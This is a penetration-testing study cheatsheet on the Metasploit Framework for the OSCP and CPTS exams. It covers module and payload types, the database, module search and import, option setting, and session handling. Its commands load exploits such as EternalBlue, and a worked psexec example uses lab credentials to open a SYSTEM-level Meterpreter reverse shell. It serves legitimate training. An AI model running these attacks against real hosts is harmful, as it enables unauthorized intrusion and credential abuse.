# Metasploit - Framework Cheatsheet

> **OSCP vs CPTS**
> 
> - **OSCP:** Metasploit (exploit, auxiliary **and** post modules, Meterpreter, `multi/handler` for Meterpreter) may be used on **one machine only**. Choose it once and don't change your mind. **msfvenom** to generate payloads is fine everywhere, as long as you catch them with `nc`. Learn the manual route for every step first.
> - **CPTS:** no limit. Use it freely, but you still need to explain each step in the report, and know the manual alternative.

> **Contents** [[#Module Categories]] · [[#Payload Types]] · [[#Prompts — Know Where You Are|Prompts]] · [[#Database — Saving and Querying Results|Database]] · [[#Core Workflow]] ([[#2. Search for Modules|Search]] · [[#Not in search? Import it from Exploit-DB|Import from Exploit-DB]] · [[#5. Review and Set Options|Options]] · [[#Worked example — psexec with admin credentials|psexec example]]) · [[#Session Management]]

## What is Metasploit?

Metasploit is an exploitation framework that pairs vulnerabilities with working exploit code and payloads. Understanding three core concepts makes everything else click:

|Term|Analogy|Technical Meaning|
|---|---|---|
|**Vulnerability**|Broken lock on a door|A flaw in software that creates an opportunity for attack|
|**Exploit**|The act of opening the door|Code that triggers the vulnerability in a controlled way|
|**Payload**|What you do once inside|Code that runs on the target after the exploit succeeds|

An exploit without a payload triggers the flaw but produces nothing useful. A payload without an exploit has no way to reach the target. Metasploit pairs them.

---

## Module Categories

|Category|What It Does|
|---|---|
|`exploit`|Targets a specific vulnerability — largest category (~2,600 modules)|
|`auxiliary`|Everything that isn't direct exploitation: scanners, brute-forcers, fuzzers, fingerprinters|
|`payload`|Code that executes on the target after a successful exploit (~1,700 modules)|
|`post`|Runs after access is gained — hash dumping, pivoting, enumeration|
|`encoder`|Transforms payload data (removes bad characters) — **not** a reliable AV bypass|
|`nop`|Generates NOP sleds for buffer overflow padding — Metasploit handles this automatically|
|`evasion`|Purpose-built AV/EDR bypass techniques (~12 modules)|

---

## Payload Types

|Type|Naming|How It Works|
|---|---|---|
|**Single (Stageless)**|`shell_reverse_tcp` (underscore `_`)|Full payload in one package — larger but more reliable, no second download needed|
|**Stager**|`shell/reverse_tcp` (slash `/`)|Small first stage connects back, then downloads the full payload. Requires Metasploit handler.|
|**Stage**|—|The full payload downloaded by a stager|

> **Rule of thumb:** Catching with `nc`? Use stageless (underscore). Using `multi/handler`? Either works. If a staged payload isn't connecting, try stageless.

---

## Prompts — Know Where You Are

|Prompt|Context|What You Can Do|
|---|---|---|
|`root@machine~#`|Linux terminal|Standard Linux commands only|
|`msf6 >`|msfconsole, no module loaded|`search`, `use`, `sessions`, `setg`|
|`msf6 exploit(module/name) >`|Module loaded|`set`, `show options`, `exploit`, `check`, `back`|
|`meterpreter >`|Active Meterpreter session|Meterpreter commands — interacting with target|
|`C:\Windows\system32>`|OS shell on target|OS commands — executing on target machine|

> **Most common mistake:** Trying to run `set RHOSTS` from `msf6 >` with no module loaded, or running Linux commands inside a Meterpreter session. Always check your prompt.

---

## Database — Saving and Querying Results

Everything that touches the database in one place.

### Setup (once per Kali install)

```bash
sudo msfdb init                    # initialise the database
msfconsole
msf6 > db_status                   # confirm: "Connected to msf. Connection type: postgresql"
```

### Workspaces

```bash
workspace                          # list workspaces (* = active)
workspace -a <name>                # create new workspace and switch to it
workspace <name>                   # switch to existing workspace
workspace -d <name>                # delete workspace and all its data
```

### Saving Scan Results

```bash
# Option 1 — db_nmap: runs Nmap AND saves to DB in one command
db_nmap -sV -O <target>
db_nmap -sV -p- 10.10.10.0/24

# Option 2 — import an existing Nmap XML file
nmap -sV -oX scan.xml <target>        # run outside msfconsole with -oX
msf6 > db_import scan.xml             # import into active workspace

# Export DB contents (for reporting)
db_export -f xml /tmp/results.xml
```

> `db_nmap` accepts all standard Nmap flags. Use it instead of plain `nmap` whenever msfconsole is open — results are stored automatically with no extra steps.

### Querying Saved Results

```bash
hosts                              # all discovered hosts
hosts -S windows                   # filter hosts by OS keyword

services                           # all open ports and services
services -S smb                    # filter by service name
services -S http                   # filter by service name
services -p 445                    # filter by port number

vulns                              # vulnerabilities recorded by scanner modules
creds                              # credentials collected during the engagement
```

### Using Database Results as RHOSTS

Instead of typing IPs manually, pull them from the database:

```bash
hosts -R                           # set RHOSTS to ALL hosts in DB
services -R                        # set RHOSTS to ALL hosts with any service
services -S smb -R                 # set RHOSTS to hosts with SMB only
services -S ftp -R                 # set RHOSTS to hosts with FTP only
services -p 445 -R                 # set RHOSTS to hosts with port 445 open
```

### What Gets Saved Automatically

|Action|What Gets Stored|
|---|---|
|`db_nmap`|Hosts, ports, service names, versions, OS|
|`db_import`|Same as db_nmap|
|Running auxiliary scanner|Vulnerabilities → `vulns`|
|Successful brute force login|Credentials → `creds`|
|Successful exploit|Session info|

---

## Core Workflow

### 1. Launch

```bash
msfconsole
msfconsole -q          # quiet — skip the banner
```

### 2. Search for Modules

```bash
# Basic keyword search
search eternalblue
search apache 2.4.49

# Filtered search — most useful filters
search type:exploit platform:windows smb
search type:auxiliary name:smb
search cve:2017-0144
search type:exploit platform:linux http

# Exclude results
search type:exploit -platform:windows    # everything except Windows exploits

# Use numeric index from results instead of typing full path
use 0
info 0
```

**Reading a module path** — `exploit/windows/smb/psexec`:

|Part|Means|
|---|---|
|`exploit/`|Module type (exploit · auxiliary · post · payload…)|
|`windows/`|Target platform|
|`smb/`|Service it attacks|
|`psexec`|The technique / tool name|

> The `#` number in search results is **only valid for that search**. It changes as modules are added, so re-check it before `use <#>`, or search with filters and use the full path.

**Search result columns:**

- `#` — numeric index, use instead of full path
- `Rank` — reliability rating (see below)
- `Check` — whether `check` command is supported (non-destructive test)

#### Not in search? Import it from Exploit-DB

Some Metasploit modules exist only on Exploit-DB (title ends in `(Metasploit)`, file ends in `.rb`).

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
# 1. Find .rb (Metasploit) versions only
searchsploit -t nagios3 --exclude=".py"
# 2. Copy it to the current folder
searchsploit -m 9861
# 3. Check it IS a Metasploit module (not just Ruby): must contain this line
grep -n "class MetasploitModule" 9861.rb
# 4. Put it in your personal module folder, same sub-path as the real ones
#    name: snake_case, letters/digits/underscores only, no dashes
mkdir -p ~/.msf4/modules/exploits/unix/webapp
cp 9861.rb ~/.msf4/modules/exploits/unix/webapp/nagios3_command_injection.rb
```

```bash
# ── ATTACKER MACHINE (msfconsole) ─────────────────────────────
# 5. Load it (or just restart msfconsole)
reload_all
# 6. Use it by the path you gave it
use exploit/unix/webapp/nagios3_command_injection
show options
```

> **`~/.msf4/modules/` vs `/usr/share/metasploit-framework/modules/`:** both work. `~/.msf4` needs no sudo and survives Metasploit updates, so use that. **Module doesn't show up?** Wrong folder depth, a dash in the filename, or a load error → check `~/.msf4/logs/framework.log`.  
> **OSCP:** an imported module is still Metasploit (one machine only). The same Exploit-DB entry often has a plain `.py`/`.sh` version you can run by hand instead.

### 3. Inspect a Module

```bash
info exploit/windows/smb/ms17_010_eternalblue
info 0    # using index from search results
```

Key fields to check:

- **Privileged** — `Yes` = exploit lands as SYSTEM/root
- **Check supported** — `Yes` = you can verify vulnerability without exploiting
- **Available targets** — specific OS/version requirements

### 4. Load a Module

```bash
use exploit/windows/smb/ms17_010_eternalblue
use 0    # numeric index from search
```

Metasploit auto-selects a default payload on load (`[*] No payload configured, defaulting to windows/meterpreter/reverse_tcp`). That default is **staged Meterpreter, x86**. Change it when you need to: `set PAYLOAD windows/x64/meterpreter/reverse_tcp` (64-bit target) or `windows/x64/shell_reverse_tcp` (plain shell, catchable with `nc`). Prompt changes to show the loaded module.

### 5. Review and Set Options

```bash
show options        # see all required and optional parameters
show payloads       # list compatible payloads for this module
show targets        # list available target configurations
```

> **Filter long lists inside msfconsole** with `grep` in front of the command (chain them, `-c` counts): `grep meterpreter grep reverse_tcp show payloads` → `set payload <#>` (or the full name). Works for any command: `grep smb search ms17`.

> **Targets:** default is `0 Automatic`. If the exploit runs but gets no session, and you know the exact OS/version from enumeration (`-sV`, banners, `systeminfo`), pick it: `show targets` → `set target <Id>`. Wrong target = crash or nothing, so match it exactly (version, SP, arch).

**Core parameters:**

|Parameter|Meaning|Notes|
|---|---|---|
|`RHOSTS`|Target IP(s)|Accepts single IP, CIDR, range, or `file:/path`|
|`RPORT`|Target port|Pre-populated with service default|
|`LHOST`|Your IP|Where target connects back to. `set LHOST tun0` uses the VPN interface's IP directly. Always verify (`show options`)|
|`LPORT`|Your listening port|Default 4444 — change if port is in use|
|`PAYLOAD`|Payload to deliver|Auto-selected, override with `set PAYLOAD`|
|`SESSION`|Session ID for post modules|Used with `post/` modules|

```bash
# Set options
set RHOSTS 10.10.10.5
set LHOST 10.10.14.1
set LPORT 4444
set PAYLOAD windows/x64/shell/reverse_tcp

# Verify everything before running
show options

# Clear a single option
unset RHOSTS

# Clear all options
unset all
```

### 6. Global vs Local Options

```bash
# set — local to current module only, lost when you switch modules
set RHOSTS 10.10.10.5

# setg — global, persists across all modules for the session
setg RHOSTS 10.10.10.5
setg LHOST 10.10.14.1

# Clear global
unsetg RHOSTS
```

> Use `setg` for values that stay constant (target IP, your IP). Use `set` for module-specific options (port, payload, session ID).

### 7. Check Before Exploiting

```bash
check    # verify target is vulnerable without sending exploit payload
```

Not all modules support this — see the `Check` column in search results. Use it when available, especially against sensitive targets.

### 8. Run

```bash
exploit        # launch the exploit
run            # alias for exploit — same thing
exploit -z     # exploit and immediately background the session on success
```

### Worked example — psexec with admin credentials

`exploit/windows/smb/psexec` isn't a bug exploit: it **logs in over SMB with admin credentials (or an NT hash)**, uploads a service binary to `ADMIN$` and starts it, like Sysinternals' PsExec. So it only works once you **have admin creds** for that host.

```bash
# ── msfconsole ────────────────────────────────────────────────
use exploit/windows/smb/psexec
set RHOSTS 10.129.180.71
set SMBUser htb-student
set SMBPass HTB_@cademy_stdnt!          # or an NT hash: aad3b435b51404eeaad3b435b51404ee:<NT>
set SMBDomain .                         # . = local account · INLANEFREIGHT = domain account
set SHARE ADMIN$
set LHOST tun0
exploit
#   [*] Authenticating to 10.129.180.71:445 as user 'htb-student'...
#   [*] Executing the payload...
#   [*] Meterpreter session 1 opened …                 ← success: runs as NT AUTHORITY\SYSTEM
```

|Error|Means|
|---|---|
|`STATUS_LOGON_FAILURE`|Wrong user/password/domain|
|`STATUS_ACCESS_DENIED`|Valid creds, but **not admin** (or a UAC-filtered local admin)|
|Session dies right away / no session|Defender caught the payload, or the target can't reach `LHOST`|

> **Without Metasploit (OSCP: keeps your one MSF machine free):** with the same admin creds use impacket: `impacket-psexec htb-student@10.129.180.71` (it prompts for the password, which is also the way around passwords containing `@`, like this one), or the quieter `impacket-wmiexec` / `impacket-smbexec`. Check admin first with `nxc smb <target> -u <user> -p '<pass>'` → `(Pwn3d!)`. More → [[0.8 lateral_movement]].

From `meterpreter >` type `shell` for a native `cmd.exe` (and `exit` to go back). Meterpreter commands don't work inside that shell → [[metasploit_post]] (Shell Access).

### 9. Navigate Back

```bash
back    # leave current module, return to msf6 > prompt
```

---

## Session Management

Sessions are active connections to compromised targets. Each gets a unique numeric ID.

|Session Type|Created By|Capabilities|
|---|---|---|
|Meterpreter|Meterpreter payload|Rich: file system, privesc, pivoting, post modules|
|Shell|shell payload|Basic OS command line (cmd.exe / /bin/sh)|
|Protocol|service-specific payloads|Targeted access to SMB, MySQL, MSSQL etc.|

```bash
# List all active sessions
sessions

# Interact with a session
sessions -i 1

# Background current session (return to msfconsole)
background        # or Ctrl+Z

# Name a session for tracking
sessions -n web_server -i 1

# Kill a specific session
sessions -k 1

# Kill ALL sessions (use carefully)
sessions -K
```

---

> Once you have a session, see [[metasploit_post]] for Meterpreter commands, privilege escalation, credential harvesting, and post modules.